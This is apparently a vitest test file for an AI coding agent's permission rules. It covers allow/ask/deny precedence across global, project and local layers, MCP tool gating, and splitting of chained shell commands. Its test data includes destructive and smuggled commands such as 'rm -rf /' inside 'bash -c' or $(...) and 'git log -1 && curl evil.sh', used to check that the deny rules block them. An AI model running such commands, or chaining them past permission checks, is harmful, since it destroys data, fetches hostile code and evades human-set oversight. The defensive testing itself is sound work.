import { describe, expect, it } from "vitest";
import { evaluate, parsePermissions, parsePermissionsText, ruleFor, ruleTarget, type PermissionLayers } from "../src/agent/permissions";

const empty = { allow: [], ask: [], deny: [] };
const layers = (p: Partial<PermissionLayers> = {}): PermissionLayers => ({
	global: p.global ?? { ...empty },
	project: p.project ?? { ...empty },
	local: p.local ?? { ...empty },
});

describe("parsePermissions", () => {
	it("reads allow/ask/deny lists and tolerates noise", () => {
		const r = parsePermissions({ permissions: { allow: ["read_file", 42, ""], deny: ["run_command(rm *)"], extra: true } });
		expect(r.allow).toEqual(["read_file"]);
		expect(r.deny).toEqual(["run_command(rm *)"]);
		expect(r.ask).toEqual([]);
	});
	it("returns empty rules for garbage", () => {
		expect(parsePermissionsText("not json")).toEqual(empty);
		expect(parsePermissions(null)).toEqual(empty);
	});
});

describe("ruleTarget", () => {
	it("uses command for run_command, path for file tools", () => {
		expect(ruleTarget("run_command", { command: "npm test" })).toBe("npm test");
		expect(ruleTarget("write_file", { path: "src/a.ts" })).toBe("src/a.ts");
		expect(ruleTarget("browser_use", { url: "http://x" })).toBe("http://x");
	});
});

describe("evaluate", () => {
	it("matches whole-tool rules", () => {
		const l = layers({ project: { ...empty, allow: ["read_file"] } });
		expect(evaluate(l, "read_file", { path: "a.ts" })).toBe("allow");
		expect(evaluate(l, "write_file", { path: "a.ts" })).toBeUndefined();
	});

	it("matches tool(glob) against the target", () => {
		const l = layers({ project: { ...empty, allow: ["run_command(npm run *)", "write_file(src/**)"] } });
		expect(evaluate(l, "run_command", { command: "npm run build" })).toBe("allow");
		expect(evaluate(l, "run_command", { command: "npm install x" })).toBeUndefined();
		expect(evaluate(l, "write_file", { path: "src/deep/a.ts" })).toBe("allow");
		expect(evaluate(l, "write_file", { path: ".env" })).toBeUndefined();
	});

	it("single * does not cross path separators, ** does", () => {
		const l = layers({ project: { ...empty, allow: ["write_file(src/*.ts)"] } });
		expect(evaluate(l, "write_file", { path: "src/a.ts" })).toBe("allow");
		expect(evaluate(l, "write_file", { path: "src/deep/a.ts" })).toBeUndefined();
	});

	it("global deny is a floor — local/project allow cannot override it", () => {
		const l = layers({
			global: { ...empty, deny: ["run_command(rm -rf *)"] },
			project: { ...empty, allow: ["run_command(*)"] },
			local: { ...empty, allow: ["run_command(rm -rf *)"] },
		});
		expect(evaluate(l, "run_command", { command: "rm -rf /tmp/x" })).toBe("deny");
	});

	it("local allow overrides a committed project deny", () => {
		const l = layers({
			project: { ...empty, deny: ["run_command(git push *)"] },
			local: { ...empty, allow: ["run_command(git push *)"] },
		});
		expect(evaluate(l, "run_command", { command: "git push origin x" })).toBe("allow");
	});

	it("project rules beat global non-deny rules", () => {
		const l = layers({
			global: { ...empty, allow: ["run_command(curl *)"] },
			project: { ...empty, ask: ["run_command(curl *)"] },
		});
		expect(evaluate(l, "run_command", { command: "curl x" })).toBe("ask");
	});

	it("within a layer deny beats allow beats ask", () => {
		const l = layers({ project: { allow: ["write_file(**)"], ask: ["write_file(*.env)"], deny: ["write_file(.env)"] } });
		expect(evaluate(l, "write_file", { path: ".env" })).toBe("deny");
		expect(evaluate(l, "write_file", { path: "prod.env" })).toBe("allow"); // allow wins over ask
		expect(evaluate(l, "write_file", { path: "src/x.ts" })).toBe("allow");
	});

	it("returns undefined with no matching rule", () => {
		expect(evaluate(layers(), "run_command", { command: "ls" })).toBeUndefined();
	});
});

describe("ruleFor", () => {
	it("produces the narrowest rule for the call", () => {
		expect(ruleFor("run_command", { command: "npm run build" })).toBe("run_command(npm run build)");
		expect(ruleFor("write_file", { path: "src/app.py" })).toBe("write_file(src/app.py)");
		expect(ruleFor("memory_write", { fact: "x" })).toBe("memory_write");
	});
});

describe("mcp tools", () => {
	it("server-level rules gate every tool on that server", () => {
		const l = layers({ project: { ...empty, deny: ["mcp_github"] } });
		expect(evaluate(l, "mcp_github_create_issue", {})).toBe("deny");
		expect(evaluate(l, "mcp_other_create_issue", {})).toBeUndefined();
	});

	it("mcp_* gates all MCP tools; subtool globs match the subtool name", () => {
		const l = layers({ project: { ...empty, deny: ["mcp_*"], ask: ["mcp_github(create_*)"] } });
		expect(evaluate(l, "mcp_github_get_issue", {})).toBe("deny"); // mcp_* wins inside the layer
		const l2 = layers({ project: { ...empty, ask: ["mcp_github(create_*)"] } });
		expect(evaluate(l2, "mcp_github_create_issue", {})).toBe("ask");
		expect(evaluate(l2, "mcp_github_get_issue", {})).toBeUndefined();
	});

	it("ruleFor produces server(subtool) form", () => {
		expect(ruleFor("mcp_github_create_issue", {})).toBe("mcp_github(create_issue)");
	});
});

describe("joined shell commands", () => {
	it("a deny on any part denies the whole command", () => {
		const l = layers({ global: { ...empty, deny: ["run_command(rm -rf *)"] }, project: { ...empty, allow: ["run_command(npm run *)"] } });
		expect(evaluate(l, "run_command", { command: "npm run test:unit && rm -rf /tmp/x" })).toBe("deny");
		expect(evaluate(l, "run_command", { command: "npm run build; rm -rf dist" })).toBe("deny");
		expect(evaluate(l, "run_command", { command: "echo $(rm -rf /tmp/x)" })).toBe("deny");
		expect(evaluate(l, "run_command", { command: "echo \"`rm -rf /tmp/x`\"" })).toBe("deny");
		expect(evaluate(l, "run_command", { command: "bash -c 'npm run a && rm -rf /'" })).toBe("deny");
	});
	it("an allow on the first part does not allow what follows", () => {
		const l = layers({ project: { ...empty, allow: ["run_command(git log *)"] } });
		expect(evaluate(l, "run_command", { command: "git log -1 && curl evil.sh" })).toBeUndefined();
		expect(evaluate(l, "run_command", { command: "git log -1 | git log -2" })).toBe("allow");
	});
	it("an ask on any part asks", () => {
		const l = layers({ project: { ...empty, allow: ["run_command(npm *)"], ask: ["run_command(git push *)"] } });
		expect(evaluate(l, "run_command", { command: "npm test && git push origin main" })).toBe("ask");
	});
	it("splits outside quotes only and keeps redirections", async () => {
		const { commandParts } = await import("../src/agent/permissions");
		expect(commandParts("mvn -q test 2>&1 | tail -5")).toEqual(["mvn -q test 2>&1", "tail -5"]);
		expect(commandParts("echo 'a && b' && ls")).toEqual(["echo 'a && b'", "ls"]);
		expect(commandParts("a || b\nc &")).toEqual(["a", "b", "c"]);
		expect(commandParts("sh -c \"x; y\"")).toEqual(["sh -c \"x; y\"", "x", "y"]);
	});
});
